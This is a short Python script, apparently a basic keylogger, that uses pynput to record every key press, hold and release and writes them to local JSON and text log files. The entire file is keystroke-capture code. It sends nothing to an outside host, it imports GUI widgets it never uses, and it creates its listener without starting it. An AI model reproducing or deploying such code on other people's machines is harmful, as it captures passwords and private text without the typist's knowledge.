from tkinter import CENTER as _CENTER
from tkinter import RIGHT as _RIGHT
from tkinter import LEFT as _LEFT
from tkinter import Tk as _Tk
from tkinter import Button as _Button
from tkinter import Label as _Label
from pynput import keyboard as _keyboard
from typing import Any as _Any
from datetime import datetime as _dt

from json import dumps as _dumps

keys_used: list | None = []
flag: bool = False
keys: str = ""
now: _dt = _dt.now()

def generate_text_log(key: _Any) -> None:
    
    # write file
    with open("./out/key_log.txt", "w+") as KEYS:
        KEYS.write(key)

def generate_json_file(used_keys: _Any) -> None:

    with open("./out/key_log.json", "+wb") as key_log:
        key_list_bytes = _dumps(used_keys).encode()
        key_log.write(key_list_bytes)

def on_press(key: _Any) -> None:

    #handles key press events

    global flag, keys_used, keys
    if not flag:
        keys_used.append({"Pressed": f"{key}"})
        flag = True

    if flag:
        keys_used.append({"Held": f"{key}"})
    generate_json_file(keys_used)


def on_release(key: _Any) -> None:
  
    # key release events ,updates log 

    
    global flag, keys_used, keys
    keys_used.append({"Released": f"{key}"})

    if flag:
        flag = False
    generate_json_file(keys_used)

    keys = keys + str(key)
    generate_text_log(str(keys))


_LISTENER = _keyboard.Listener(on_press=on_press, on_release=on_release)